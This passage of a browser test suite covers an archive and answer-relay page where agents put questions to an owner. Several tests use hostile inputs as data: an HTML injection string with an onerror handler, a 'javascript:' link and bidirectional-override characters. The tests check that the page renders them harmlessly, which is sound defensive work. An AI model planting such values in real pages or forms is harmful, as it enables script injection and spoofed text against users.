    const seen = async (id) => (await page.get(cells(id))).map((c) => c.replace(/\s+/g, " "));
    const when = /^today, \d\d:\d\d$/;
    for (const [id, decision, record] of [
      ["chosen", "Keep only the small ones", "docs/log.md"],
      ["own", "In your own words neither of them", "—"],
      ["withdrawn", "Withdrawn by the agent It was decided elsewhere.", "—"],
      ["unseen", "Removed by you No agent has seen this yet. Until one does, it stays here.", "—"],
      ["seen", "Removed by you", "—"],
    ]) {
      const [title, decided, at, where] = await seen(id);
      assert.deepEqual([title, decided, where], [`Title ${id}`, decision, record]);
      assert.match(at, when);
    }
    const spoken = await page.spoken();
    const names = (role) => spoken.filter((n) => n.role === role).map((n) => n.name);
    assert.deepEqual(names("table"), ["Archive"]);
    assert.deepEqual(names("columnheader"), ["Select all", "Ask", "Decision", "When", "Written down in"]);
    assert.equal(names("row").length, 6);
    for (const id of ["chosen", "own", "withdrawn", "unseen", "seen"]) assert(names("checkbox").includes(`Select: Title ${id}`));
    return page;
  },

  async "a relayed answer shows the choice, the owner's words and where they are from, and a reopening undoes it"() {
    const page = await show(["one", "two"], { phone: true });
    await prepare(page, "two", null, "my own words");
    await open(page, "one");
    const relay = (id, given) => board("relay", { id, given });
    const hostile = "Keep <img src=x onerror=pwn()> them";
    await relay("one", { choice: "a", quote: hostile, link: "http://chat.example/7", record: "docs/log.md" });
    const put = "The agent engineering has put an answer here that you gave elsewhere.";
    await page.until("the page leads on from it", expanded("two"));
    await open(page, "one");
    await page.until("the ask says so", says("one", `${put} If you gave none, reopen the ask in the archive.`));
    assert(await page.get(says("one", "Relayed by the agent engineering just now")));
    assert(await page.get(says("one", "Your words, as the agent engineering quotes them")));
    await relay("two", { quote: "Neither", link: "javascript:pwn()" });
    await open(page, "two");
    await page.until("the text that was on its way is safe", says("two", `${put} Your text was not sent. To send it, reopen the ask in the archive.`));
    assert(await page.get(says("two", "Your words, as the agent engineering quotes them")), "the quote stands there as the owner's own note");

    await go(page, "#archive");
    await page.until("both are in the table", `${ROWS}.length === 2`);
    const decided = async (id) => (await page.get(`${row(id)}.cells[2].innerText`)).replace(/\s+/g, " ").trim();
    const by = String.raw`today, \d\d:\d\d · relayed by the agent engineering Where you said it:`;
    assert.match(await decided("one"), new RegExp(`^Keep “Keep <img src=x onerror=pwn\\(\\)> them” ${by} http://chat\\.example/7$`));
    assert.match(await decided("two"), new RegExp(`^In your own words “Neither” ${by} javascript:pwn\\(\\)$`));
    assert.deepEqual(await page.get(`[...document.querySelectorAll("#archive-rows [data-part=origin] a")].map((a) => [a.href, a.rel])`), [["http://chat.example/7", "noopener noreferrer"]]);
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");

    await go(page, "#archive/one");
    const entry = `document.getElementById("archive-entry").innerText`;
    await page.until("the ask shows", `${entry}.includes(${JSON.stringify(put)})`);
    for (const words of ["Your words, as the agent engineering quotes them", hostile, "http://chat.example/7", "docs/log.md"]) {
      assert(await page.get(`${entry}.includes(${JSON.stringify(words)})`), words);
    }
    await press(page, "archive-reopen");
    await yes(page);
    // Another reading can bring the tag before the reply that leads out of the archive.
    await page.until("it waits for the owner", `${card("one")} && ${tagged("one", "Reopened")} && ${expanded("one")}`);
    // What the agent wrote is there to be read, and never goes out as the owner's.
    assert(await page.get(says("one", `What the agent engineering had put here no longer counts: Keep, “${hostile}”`)));
    assert.deepEqual(await page.get(`(({ note, options, again }) => [note.value, options.querySelectorAll(":checked").length, again.hidden])(opened.part)`), ["", 0, true]);
    await page.get(`${card("one")}.querySelector("input[value=b]").click()`);
    await sendAll(page);
    await until("the owner's own answer is there", async () => (await answerTo("one")).choice === "b");
    const own = await answerTo("one");
    assert.deepEqual([own.note, own.via.kind], ["", "page"]);
    // What they had put off with their own words is theirs again.
    for (const id of ["three", "four"]) await push(id);
    await sendAnswer("three", { choice: "later", note: "not before the sale" });
    // A program put this one off, not the owner.
    const direct = { "Content-Type": "application/json", Authorization: `Bearer ${await board("signed-in")}` };
    const body = JSON.stringify({ choice: "later", note: "a program's", for: T1, askVersion: 1 });
    assert.equal((await fetch(`${base}/api/asks/four/answer`, { method: "POST", headers: direct, body })).status, 200);
    for (const id of ["three", "four"]) {
      await relay(id, { choice: "a", quote: "yes" });
      await reopenElsewhere(id);
    }
    await page.until("it is back", `${card("three")} && ${tagged("three", "Reopened")}`);
    await open(page, "three");
    await page.until("their note is back", `opened.reopened && opened.part.note.value === "not before the sale"`);
    assert.deepEqual(await page.get(`[opened.part.options.querySelectorAll(":checked").length, opened.part.again.textContent, opened.prepared]`), [0, "This is my answer", false]);
    await page.until("the other one is back", `${card("four")} && ${tagged("four", "Reopened")}`);
    await open(page, "four");
    assert.deepEqual(await page.get(`[opened.ask.id, opened.answer.later.note, opened.part.note.value, opened.part.again.hidden]`), ["four", "a program's", "", true]);

    // Put off elsewhere it is for later, and the agent's words don't stand in the form.
    await push("five");
    await relay("five", { later: true, quote: hostile, link: "the chat, 9:12" });
    await page.until("it is put off", `${card("five")} && ${tagged("five", "Later")}`);
    await open(page, "five");
    await page.until("it says by whom", says("five", `Relayed by the agent engineering just now: “${hostile}” · the chat, 9:12`));
    assert.deepEqual(await page.get(`[opened.group, opened.needsOwner, opened.part.note.value, opened.part.again.hidden, opened.prepared]`), ["later", false, "", true, false]);
    await page.get(`${card("five")}.querySelector("input[value=a]").click()`);
    await sendAll(page);
    await until("the owner's own answer is there", async () => (await answerTo("five")).choice === "a");
    assert.deepEqual([(await answerTo("five")).note, (await answerTo("five")).via.kind], ["", "page"]);
    await push("six");
    await relay("six", { later: true, link: "the chat, 9:12" });
    await page.until("so is this one", `${card("six")} && ${tagged("six", "Later")}`);
    await open(page, "six");
    await page.until("it says where", says("six", "Relayed by the agent engineering just now: the chat, 9:12"));
    // Taken back after that it has no answer.
    await board("withdraw", { id: "six" });
    await page.until("it has ended", `${card("six")} && ${tagged("six", "Withdrawn")}`);
    await open(page, "six");
    await page.until("it says how", says("six", "Withdrawn by the agent just now"));
    return page;
  },

  async "an ask that was answered in the chat says what was said there, by the agent's word"() {
    base = await board("fresh");
    const page = await openTab();
    await page.load();
    for (const id of ["chat", "same", "long", "short", "program", "both"]) await push(id);
    await page.until("all show", `document.querySelectorAll("#open > .card").length === 6`);
    await board("withdraw", { id: "chat", reason: "Answered in the chat: Small <b>(note: for now)" });
    // These had an answer on the board, the last one another than in the chat.
    await sendAnswer("same", { choice: "a", note: "mine" });
    await board("settle", { id: "same", record: "Answered in the chat: Keep (note: mine)" });
    const long = "n".repeat(600);
    const cut = `Keep (note: ${"n".repeat(465)}…`;
    await sendAnswer("long", { choice: "a", note: long });
    await board("settle", { id: "long", record: `Answered in the chat: ${cut}` });
    // The owner's own dots are no cut.
    await sendAnswer("short", { choice: null, note: "Wait for the release" });
    await board("settle", { id: "short", record: "Answered in the chat: Wait…" });
    await sendAnswer("program", { choice: "b", note: "a\u202eb" }, { byProgram: true });
    await board("settle", { id: "program", record: "Answered in the chat: Keep\u2069" });
    await prepare(page, "both", null, "still writing");
    await sendAnswer("both", { choice: "b", note: "mine" });
    await page.until("the other answer shows", says("both", "You have answered this somewhere else meanwhile"));
    await board("settle", { id: "both", record: "Answered in the chat: Keep" });

    const isolated = (text) => `\u2068${text}\u2069`;
    const inChat = (said) => `You answered this in the chat, says the agent: ${isolated(said)}`;
    // It names both answers: what an agent writes may not hide the one on the board, nor may that one look as if it held.
    const differs = `The agent has taken your answer from the chat, it says: ${isolated("Keep")}. Your answer here on the board did not count: ${isolated("Remove (note: mine)")}.`;
    const program = `The agent has taken your answer from the chat, it says: ${isolated("Keep\\u2069")}. An answer that a program gave here on the board did not count: ${isolated("Remove (note: a\\u202eb)")}.`;
    const short = `The agent has taken your answer from the chat, it says: ${isolated("Wait…")}. Your answer here on the board did not count: ${isolated("Wait for the release")}.`;
    const words = { chat: inChat("Small <b>(note: for now)"), same: inChat("Keep (note: mine)"), long: inChat(cut), short, program, both: differs };
    const shown = (node, text) => `${node}.textContent.includes(${JSON.stringify(text)})`;
    await page.until("what wasn't sent is explained", says("both", `${differs} Your text was not sent.`));
    for (const [id, text] of Object.entries(words)) {
      await page.until(`the card ${id} says it`, shown(card(id), text));
      const all = await page.get(`${card(id)}.textContent`);
      assert.match(all, /Answered in the chat, says the agent, just now/);
      assert.doesNotMatch(all, /taken your (earlier )?answer on|Taken on/);
    }
    assert.match(await page.get(`${listed("chat")}.textContent`), /Answered in the chat, says the agent/);
    const options = (id) => page.get(`${card(id)}.querySelector("[data-part=options]").hidden`);
    assert.deepEqual([await options("same"), await options("both")], [false, true]);
    // What a template would show as marked.
    const marks = (id) => page.get(`${cardOf(id)}.marks().choice`);
    assert.deepEqual([await marks("same"), await marks("both")], ["a", null]);
    await page.get(`${card("both")}.querySelector("[data-part=dismiss]").click()`);

    await page.until("all have ended", `${COUNT} === "Archive 6"`);
    await go(page, "#archive");
    await page.until("the table shows", `${ROWS}.length === 6 && ${TITLES}`);
    const seen = async (id) => (await page.get(cells(id))).map((c) => c.replace(/\s+/g, " "));
    assert.equal((await seen("chat"))[1], "Answered in the chat, says the agent Small <b>(note: for now)");
    assert.equal((await seen("same"))[1], `Keep mine ${words.same}`);
    const [, decided, , where] = await seen("both");
    assert.deepEqual([decided, where], [`Answered in the chat, says the agent ${differs}`, "—"]);
    // How the answer on the board came stays there too.
    assert.match(await page.get(`${row("both")}.textContent`), /on the board's computer|from outside/);
    const entry = `document.querySelector("#archive-entry")`;
    for (const [id, text] of Object.entries(words)) {
      await go(page, `#archive/${id}`);
      await page.until(`${id} is there alone`, shown(entry, text));
      assert.equal(await page.get(`${entry}.querySelector("[data-part=reason]").hidden`), true);
      const marked = await page.get(`${entry}.querySelector("input:checked")?.value ?? null`);
      const isSame = ["same", "long"].includes(id);
      assert.equal(marked, isSame ? "a" : null, id);
      assert.equal(await page.get("marksIn(single).choice"), isSame ? "a" : null, id);
      assert.equal(await page.get(`${entry}.querySelector("[data-part=decision]").hidden`), !isSame, id);
    }
    // A relayed one isn't an answer here that didn't count, and says itself whose word it is.
    await push("relayed");
    await board("relay", { id: "relayed", given: { choice: "a", quote: "yes", record: "Answered in the chat: Remove" } });
    await page.until("one more has ended", `${COUNT} === "Archive 7"`);
    await go(page, "#archive/relayed");
    await page.until("it is there alone", shown(entry, "The agent engineering has put an answer here that you gave elsewhere."));
    assert.equal(await page.get(`${entry}.querySelector("input:checked")?.value ?? null`), "a");
    return page;
  },

  async "on a phone each row of the archive is a block of its own, and still a table to a screen reader"() {
    const page = await showArchive(["one", "two"], { phone: true });
    await settled("wide", { title: `Title wide ${"w".repeat(880)}`, record: `https://example.org/${"r".repeat(400)}`, note: "n".repeat(400) });
    await page.until("one more", shows("Show 1 more"));
    await press(page, "archive-more");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    const small = `[...document.querySelectorAll("button, .pick label, #archive-back")].filter((b) => b.offsetParent && b.offsetHeight < 44).map((b) => b.innerText)`;
    assert.deepEqual(await page.get(small), [], "too small for a thumb");
    assert(await page.get(`(([, title, decision, when]) => title.getBoundingClientRect().bottom <= decision.getBoundingClientRect().top && decision.getBoundingClientRect().bottom <= when.getBoundingClientRect().top)(${row("one")}.cells)`));
    assert(await page.get(shows("Select all")));
    const roles = (await page.spoken()).map((n) => n.role);
    for (const [role, count] of [["table", 1], ["row", 4], ["columnheader", 5], ["cell", 15]]) {
      assert.equal(roles.filter((r) => r === role).length, count, role);
    }
    await pick(page, "wide");
    await press(page, "archive-delete");
    assert.equal(await page.get(`document.getElementById("question").scrollWidth <= document.getElementById("question").clientWidth`), true, "the question is cut");
    assert.equal(await page.get(`document.getElementById("question-yes").getBoundingClientRect().bottom <= innerHeight || document.getElementById("question").scrollHeight > document.getElementById("question").clientHeight`), true, "its buttons are out of reach");
    return page;
  },

  async "the archive and each ask in it have an address: back, reload and a link lead there"() {
    base = await board("fresh");
    const odd = "kbd-x";
    await settled(odd, { why: "because", context: ["a paragraph"], record: "docs/log.md", note: "only the small ones" });
    await settled("two");
    const page = await openTab();
    page.url = `${base}/#archive`;
    await page.load();
    await page.until("the table shows", `${ROWS}.length === 2`);
    await page.tabTo(`Title ${odd}`);
    await page.press("Enter");
    await page.until("the ask shows", `${HEADING} === "Title ${odd}"`);
    assert.equal(await page.focused(), `Title ${odd}`);
    const entry = `document.getElementById("archive-entry")`;
    const all = await page.get(`${entry}.innerText`);
    for (const words of [`Question ${odd}?`, "because", "a paragraph", "One week of work.", "Answer: Keep", "docs/log.md", "only the small ones", "The board doesn't hear when the work is done."]) {
      assert(all.includes(words), words);
    }
    assert.deepEqual(await page.get(`[...${entry}.querySelectorAll("input")].map((i) => [i.value, i.checked, i.disabled])`), [["a", true, true], ["b", false, true]]);
    await page.reload();
    await page.until("a reload stays there", `${HEADING} === "Title ${odd}"`);
    await page.get("history.back()");
    await page.until("back leads to the table", TITLES);
    await go(page, `#archive/${odd}`);
    await page.until("the ask shows again", `${HEADING} === "Title ${odd}"`);
    await press(page, "archive-back");
    await page.until("the link leads to the table", TITLES);
    assert.equal(await page.focused(), `Title ${odd}`, "the place in the table is lost");
    assert.equal(await page.get(`document.getElementById("archive-back").checkVisibility()`), false, "it leads to where the owner is");
    await press(page, "home");
    await page.until("and the house on to the open asks", `!document.getElementById("archive-view").checkVisibility()`);
    assert.match(await page.focused(), /There is no open ask/);

    await go(page, "#archive/two");
    await page.until("the ask shows", `${HEADING} === "Title two"`);
    await press(page, "archive-delete");
    await page.get("history.back()");
    await page.until("a question goes with its view", `!${ASKED}`);

    await go(page, "#archive/nothing");
    await page.until("an unknown one says so", shows("This ask is not on the board."));
    assert.equal(await page.get(HEADING), "Not in the archive");
    await push("three");
    await go(page, "#archive/three");
    await page.until("so does an open one", shows("This ask is open. It is with the open asks."));
    await board("withdraw", { id: "three", reason: "It was decided elsewhere." });
    await page.until("once it has ended, it shows", `${HEADING} === "Title three" && ${shows("It was decided elsewhere.")}`);
    await go(page, "#archive/%");
    await page.until("a broken address breaks nothing", shows("This ask is not on the board."));

    // A device's link pasted here is still one.
    await go(page, "#archive");
    await page.get(`location.href = ${JSON.stringify(await newLink(await board("signed-in")))}`);
    await page.until("it is told", `document.getElementById("unused").offsetParent !== null`);
    assert.equal(await page.get("location.hash"), "");
    return page;
  },

  async "nothing comes into the open table or leaves it by itself"() {
    const page = await showArchive(["one", "two", "three"]);
    await pick(page, "one");
    await pick(page, "two");
    await page.get(`${row("three")}.querySelector("input").focus()`);
    await settled("four");
    await board("delete", { id: "one" });
    await reopenElsewhere("two");
    await page.until("it says what is new", shows("Show 1 more"));
    await page.until("and what has left", `${row("one")}.innerText.includes("No longer on the board.") && ${row("two")}.innerText.includes("Open again. It is with the open asks.")`);
    assert.equal(await page.get(TITLES), "Title three,Title two,Title one");
    assert.deepEqual([await page.get(picked("one")), await page.get(picked("two"))], [false, false], "they can still be deleted");
    assert(await page.get(`document.activeElement === ${row("three")}.querySelector("input")`), "the focus is lost");
    assert.equal(await page.get(`document.getElementById("archive-count").textContent`), "2");
    await pick(page, "three");
    await comeBack(page);
    await page.until("who comes back sees the board as it is", `${TITLES} === "Title four,Title three"`);
    assert(await page.get(`document.activeElement === ${row("three")}.querySelector("input")`), "the focus is lost");
    await settled("five");
    await page.until("it says what is new", shows("Show 1 more"));
    await press(page, "archive-more");
    assert.equal(await page.get(TITLES), "Title five,Title four,Title three");
    assert(await page.get(picked("three")), "the choice is lost");
    assert.equal(await page.focused(), "Archive");

    // The same for the one that is open with its texts.
    await go(page, "#archive/three");
    await page.until("it shows", `${HEADING} === "Title three"`);
    await page.get(`document.getElementById("archive-entry").firstElementChild.dataset.mark = "drawn once"`);
    await settled("six");
    await page.until("the board was read since", `document.getElementById("archive-count").textContent === "4"`);
    assert.equal(await page.get(`document.getElementById("archive-entry").firstElementChild.dataset.mark`), "drawn once", "a sound would stop");
    await reopenElsewhere("three");
    await page.until("it says so", `${STATE}.includes("Open again.")`);
    assert(await page.get(shows("Question three?")), "it vanished under the owner's eyes");
    assert.deepEqual([await page.get(off("reopen")), await page.get(off("delete"))], [true, true]);
    return page;
  },

  async "one ask, several or all are deleted, after one question"() {
    const page = await showArchive(["one", "two", "three", "four", "five", "six", "seven"]);
    await push("later");
    await sendAnswer("later", { choice: "b" });
    await push("unseen");
    await board("remove", { id: "unseen" });
    await page.until("one more", shows("Show 1 more"));
    await press(page, "archive-more");
    // The one that ended last comes first.
    assert.equal(await page.get(TITLES), "unseen,seven,six,five,four,three,two,one".split(",").map((id) => `Title ${id}`).join());
    assert.deepEqual([await page.get(off("delete")), await page.get(off("reopen"))], [true, true]);
    assert(await page.get(`${row("unseen")}.querySelector("input").disabled`), "its agent would never learn of the removal");

    const box = (name) => page.get(`document.activeElement.getAttribute("aria-label") === "Select: Title ${name}"`);
    while (!(await box("one"))) await page.press("Tab");
    await page.press("Space");
    assert.equal(await page.get(STATE), "1 selected.");
    await page.get(`document.getElementById("archive-title").focus()`);
    await page.tabTo("Delete selected (1)");
    await page.press("Enter");
    const told = "This can't be undone. The board's own backups keep it for up to 8 more days as a rule. What the agent wrote down elsewhere stays.";
    assert((await page.get(ASKED)).includes(told));
    assert((await page.spoken()).some((n) => n.role === "dialog" && n.name === "Delete this ask for good?" && n.modal));
    assert.equal(await page.focused(), "Cancel");
    await page.press("Escape");
    assert.equal(await page.get(ASKED), "");
    assert.equal(await page.focused(), "Delete selected (1)", "the focus is lost");
    await page.press("Enter");
    await page.press("Enter");
    assert.equal(await page.get(ASKED), "", "Enter twice was enough");
    assert.equal(await page.get(`${ROWS}.length`), 8);
    await page.press("Enter", "Tab");
    assert.equal(await page.focused(), "Delete");
    await page.press("Enter");
    await page.until("it is gone", `${SAID} === "1 ask deleted."`);
    assert.equal(await page.get(`Boolean(${row("one")})`), false);
    assert.equal(await page.focused(), "Archive", "the focus is lost");
    assert.equal(await page.get(STATE), "Select the asks to delete, or one to reopen.");

    for (const id of ["two", "three"]) await pick(page, id);
    assert.equal(await page.get(SAID), "", "the old message stays");
    assert.equal(await page.get(`document.getElementById("archive-all").indeterminate`), true);
    assert.equal(await page.get(STATE), "2 selected. Only one ask at a time can be reopened.");
    await press(page, "archive-delete");
    assert((await page.get(ASKED)).includes("Delete these 2 asks for good?"));
    await page.get(`document.getElementById("question-yes").dispatchEvent(new MouseEvent("click", { detail: 2 }))`);
    await new Promise((done) => setTimeout(done, 200));
    assert.equal(await page.get(`${ROWS}.length`), 7, "a double click was enough");
    await yes(page);
    await page.until("they are gone", `${SAID} === "2 asks deleted." && ${ROWS}.length === 5`);

    await press(page, "archive-all");
    assert.equal(await page.get(STATE), "4 selected. Only one ask at a time can be reopened.", "one that can't be deleted is selected");
    await press(page, "archive-delete");
    // One more ends while the question is open, and the owner comes back to it from another tab.
    await board("settle", { id: "later" });
    await comeBack(page);
    await page.until("it is in the table", row("later"));
    assert((await page.get(ASKED)).includes("Delete these 4 asks for good?"));
    await yes(page);
    await page.until("they are gone", `${SAID} === "4 asks deleted."`);
    assert.equal(await page.get(TITLES), "Title later,Title unseen");

    // One that is open with its texts leads back to the table.
    await go(page, "#archive/later");
    await page.until("it shows", `${HEADING} === "Title later"`);
    await deletePicked(page);
    await page.until("it is gone", `${SAID} === "1 ask deleted." && ${TITLES} === "Title unseen"`);
    assert.equal(await page.get("location.hash"), "#archive");
    await board("settle", { id: "unseen" });
    await page.until("its agent has seen the removal", `!${row("unseen")}.querySelector("input").disabled`);
    await pick(page, "unseen");
    await deletePicked(page);
    await page.until("the archive is empty", shows("Nothing here. An ask comes here once it has ended."));
    return page;
  },

  async "a question names five asks and counts the rest"() {
    const ids = ["one", "two", "three", "four", "five", "six", "seven"];
    const page = await showArchive(ids);
    await press(page, "archive-all");
    await press(page, "archive-delete");
    const asked = await page.get(ASKED);
    assert.deepEqual(ids.filter((id) => !asked.includes(`Title ${id}`)), ["one", "two"]);
    assert(asked.includes("And 2 more."));
    return page;
  },

  async "a reopened ask waits for a new answer, and the same one will do"() {
    base = await board("fresh");
    await settled("one", { record: "docs/log.md" });
    for (const id of ["two", "withdrawn", "removed", "unseen"]) await push(id);
    await board("withdraw", { id: "withdrawn" });
    for (const id of ["removed", "unseen"]) await board("remove", { id });
    await board("settle", { id: "removed" });
    const page = await openTab({ phone: true });
    page.url = `${base}/#archive`;
    await page.load();
    await page.until("the table shows", `${ROWS}.length === 4`);
    for (const [id, why] of [
      ["withdrawn", "The agent has withdrawn this ask, so it can't be reopened."],
      ["removed", "You have removed this ask, so it can't be reopened."],
    ]) {
      await pick(page, id);
      assert.equal(await page.get(STATE), `1 selected. ${why}`);
      assert.deepEqual([await page.get(off("reopen")), await page.get(off("delete"))], [true, false]);
      await pick(page, id);
    }
    await go(page, "#archive/unseen");
    await page.until("it says why", `${STATE} === "You have removed this ask, and no agent has seen that yet. Until one does, it stays here."`);
    assert.deepEqual([await page.get(off("reopen")), await page.get(off("delete"))], [true, true]);
    await go(page, "#archive");
    await page.until("the table shows", TITLES);

    await pick(page, "one");
    assert.equal(await page.get(STATE), "1 selected.");
    await press(page, "archive-reopen");
    assert((await page.get(ASKED)).includes("What it has done with this answer already isn't undone, and it may be working on it now."));
    assert((await page.get(ASKED)).includes("Title one"));
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    await yes(page);
    await page.until("it waits", `${card("one")} && ${tagged("one", "Reopened")}`);
    // The board may be read before its reply to the reopening is there.
    await page.until("the page leaves the archive", `!place().archive`);
    assert(await page.get(says("one", "You have reopened this ask. The answer below no longer counts")));
    assert(await page.get(says("one", "docs/log.md")));
    assert.match(await page.focused(), /^Title one/);
    assert.equal(await page.get(`document.getElementById("count").textContent`), "2 asks wait for you");
    assert.equal(await page.get(COUNT), "Archive 3");
    assert.equal((await answerTo("one")).reopened, true);
    page.url = base;
    await page.load();
    await page.until("it still waits after a reload", `${card("one")} && ${tagged("one", "Reopened")}`);
    await open(page, "one");
    assert.equal(await page.get(SEND), "Send", "it went by itself into the next sending");
    await click(page, "one", "Same answer again");
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("x");
    await page.press("Backspace");
    assert.equal(await page.get(SEND), "Send 1 answer", "a letter that is gone again takes it back");
    await click(page, "one", "Take back");
    for (const choice of ["b", "a"]) await page.get(`${card("one")}.querySelector("input[value=${choice}]").click()`);
    assert.equal(await page.get(SEND), "Send 1 answer", "the old option, chosen again, isn't an answer");
    // An option that was only tried says nothing of an old answer in the owner's own words.
    await push("words");
    await sendAnswer("words", { choice: null, note: "x" });
    await board("settle", { id: "words" });
    await reopenElsewhere("words");
    await page.until("it is open", `${card("words")} && ${tagged("words", "Reopened")}`);
    await prepare(page, "words", "a");
    assert.equal(await page.get(SEND), "Send 2 answers");
    await click(page, "words", "Clear choice");
    assert.equal(await page.get(SEND), "Send 1 answer", "the old words count again");
    await sendAll(page);
    await page.until("the same answer again counts", tagged("one", "Answered: Keep"));
    await open(page, "one");
    await page.until("it says so", says("one", "Sent."));
    assert.equal((await answerTo("one")).reopened, undefined);
    return page;
  },

  async "a text that came too late is sent after a reopening, here or in another browser"() {
    const page = await show(["one", "two"]);
    for (const id of ["one", "two"]) {
      await answer(page, id, "a");
      await page.until("it is sent", tagged(id, "Answered: Keep"));
      await open(page, id);
      await page.get(`${card(id)}.querySelector("textarea").focus()`);
      await page.type("only the small ones");
      await board("settle", { id });
      await page.until("it says so", says(id, "Your text was not sent. To send it, reopen the ask in the archive."));
    }
    await comeBack(page);
    await push("three");
    await page.until("the page has read the board", card("three"));
    await open(page, "one");
    assert(await page.get(says("one", "only the small ones")), "the text is out of sight");
    await page.load();
    await page.until("it outlives a reload", `${card("one")} && ${says("one", "only the small ones")}`);
    await page.get(`[...${card("one")}.querySelectorAll("a")].find((a) => a.innerText === "See it in the archive").click()`);
    await page.until("the ask shows", `${HEADING} === "Title one"`);
    await press(page, "archive-reopen");
    await yes(page);
    const back = (id) => page.until("the text is back in its field", `${isReady(id)} && ${note(id)} === "only the small ones"`);
    await back("one");
    await sendAll(page);
    await page.until("it is sent", `!busy && ${tagged("one", "Answered: Keep")}`);
    assert.equal((await answerTo("one")).note, "only the small ones");

    await reopenElsewhere("two");
    await back("two");
    assert.equal(await page.get(says("two", "was not sent")), false);
    return page;
  },

  async "an old page neither reopens nor deletes what has ended anew, and names what stays"() {
    const page = await showArchive(["again", "open", "gone", "left"]);
    const poll = await holdBoard(page);
    await poll.hold();
    await endAnew("again");
    await reopenElsewhere("open");
    await board("delete", { id: "gone" });

    await pick(page, "again");
    await press(page, "archive-reopen");
    await yes(page);
    await page.until("it says why not", `${SAID} === "This ask was reopened and answered again since. It was not reopened."`);
    await pick(page, "again");
    await pick(page, "gone");
    await press(page, "archive-reopen");
    await yes(page);
    await page.until("it says why not", `${SAID} === "This ask is no longer on the board. It was not reopened."`);
    await press(page, "archive-all");
    await deletePicked(page);
    const kept = "2 asks deleted. Not deleted, because reopened since: Title open, Title again.";
    await page.until("it says what stays", `${SAID} === ${JSON.stringify(kept)}`);
    assert.equal(await page.get(TITLES), "Title open,Title again");
    poll.release();
    await page.until("the rows say it too", `${row("open")}.innerText.includes("Open again.") && ${row("again")}.innerText.includes("Reopened since, and ended again.")`);
    // What the owner has to read outlives the reading of the board that proves it.
    assert.equal(await page.get(SAID), kept);
    await press(page, "archive-more");
    assert.equal(await page.get(TITLES), "Title again");
    assert((await page.get(cells("again")))[1].startsWith("Remove"));
    return page;
  },

  async "what a lost reply did is told by the board, not guessed"() {
    const page = await showArchive(["one", "two", "three", "four", "five", "six"]);
    const signedIn = await board("signed-in");
    let arrives = true;
    const poll = await holdBoard(page, async ({ url, postData }) => {
      if (arrives) assert((await send(url.split("/api/")[1], JSON.parse(postData), signedIn)).ok);
      await poll.hold();
      return "lost";
    });
    const lose = async (action, ids, meanwhile = () => {}) => {
      for (const id of ids) await pick(page, id);
      await press(page, `archive-${action}`);
      await yes(page);
      await page.until("it doesn't say more than it knows", `${SAID} === ${JSON.stringify(NO_REPLY)}`);
      await meanwhile();
      poll.release();
    };
    await lose("reopen", ["one"]);
    await page.until("it was reopened", `${card("one")} && ${tagged("one", "Reopened")} && ${card("one")}.offsetParent`);
    await go(page, "#archive");
    await page.until("the table shows", TITLES);
    await lose("delete", ["two"]);
    await page.until("it was deleted", `${SAID} === "1 ask deleted."`);
    // It was reopened, but the page never sees it open: another device was faster.
    await lose("reopen", ["three"], async () => {
      await sendAnswer("three", { choice: "b" });
      await board("settle", { id: "three" });
    });
    await page.until("it doesn't say that nothing was done", `${SAID} === "This ask was reopened and answered again since."`);
    arrives = false;
    await lose("reopen", ["four"]);
    await page.until("it wasn't", `${SAID} === "It was not reopened. Try again."`);
    await pick(page, "four");
    await lose("delete", ["four", "five", "six"], async () => {
      await endAnew("four");
      await board("delete", { id: "five" });
    });
    await page.until("each has its own word", `${SAID} === "1 ask deleted. Not deleted, because reopened since: Title four. Not deleted: Title six. Try again."`);
    return page;
  },

  async "what came of a change is told also when the owner has gone on meanwhile, and takes nothing out of their hands"() {
    const page = await showArchive(["one", "two", "three"]);
    await push("open");
    let reply = null;
    const poll = await holdBoard(page, () => new Promise((done) => (reply = done)));
    const pickOnly = async (id) => {
      await page.get(`document.querySelectorAll("#archive-rows input:checked").forEach((box) => box.click())`);
      await pick(page, id);
    };
    const leaveDuring = async (action, id) => {
      reply = null;
      await pickOnly(id);
      await press(page, `archive-${action}`);
      await yes(page);
      await until("it is on its way", () => reply);
      await go(page, "");
      await page.until("the open asks show", `!document.getElementById("list").hidden`);
    };
    await leaveDuring("delete", "one");
    reply({ body: JSON.stringify({ kept: ["one"] }) });
    await page.until("it says what stays", `${SAID} === "Not deleted, because reopened since: Title one." && ${TITLES}`);
    assert.equal(await page.focused(), "Archive");
    await leaveDuring("reopen", "two");
    reply({ status: 409, body: JSON.stringify({ code: "end_moved" }) });
    await page.until("it says why not", `${SAID} === "This ask was reopened and answered again since. It was not reopened." && ${TITLES}`);
    // A deletion that was done is no reason to take the owner back.
    await leaveDuring("delete", "one");
    reply(null);
    await page.until("it is gone", `!${ASKED} && ${COUNT} === "Archive 2"`);
    assert.equal(await page.get("place().archive"), false);
    assert.match(await page.focused(), /^Archive/, "the focus is lost");

    // A lost reopening, and the owner has gone on to something else before the board is back.
    await go(page, "#archive");
    await page.until("the table shows", TITLES);
    reply = null;
    await pickOnly("two");
    await press(page, "archive-reopen");
    await yes(page);
    await until("it is on its way", () => reply);
    await poll.hold();
    await reopenElsewhere("two");
    reply("lost");
    await page.until("it doesn't say more than it knows", `${SAID} === ${JSON.stringify(NO_REPLY)}`);
    await pick(page, "two");
    await pick(page, "three");
    await press(page, "archive-delete");
    poll.release();
    await page.until("the board was read", `${row("two")}.innerText.includes("Open again.")`);
    await new Promise((done) => setTimeout(done, 200));
    assert((await page.get(ASKED)).includes("Title three"), "the question was taken away");
    assert.equal(await page.get("location.hash"), "#archive");
    return page;
  },

  async "a deletion in parts tells of each part, also when the last one got no reply"() {
    base = await board("fresh");
    for (const id of ["one", "two", "three", "four"]) await settled(id);
    const page = await openTab();
    page.url = `${base}/#archive`;
    const script = await (await fetch(`${base}/archive.js`)).text();
    const small = script.replace("MOST_AT_ONCE = 500;", "MOST_AT_ONCE = 2;");
    assert.notEqual(small, script);
    let parts = 0;
    await page.intercept(`${base}/*`, async ({ url }) => {
      if (url.endsWith("/archive.js")) return { type: "text/javascript", body: small };
      if (!url.endsWith("/delete")) return null;
      if (parts++) return "lost";
      await reopenElsewhere("three");
      return null;
    });
    await page.load();
    await page.until("the table shows", `${ROWS}.length === 4`);
    await press(page, "archive-all");
    await deletePicked(page);
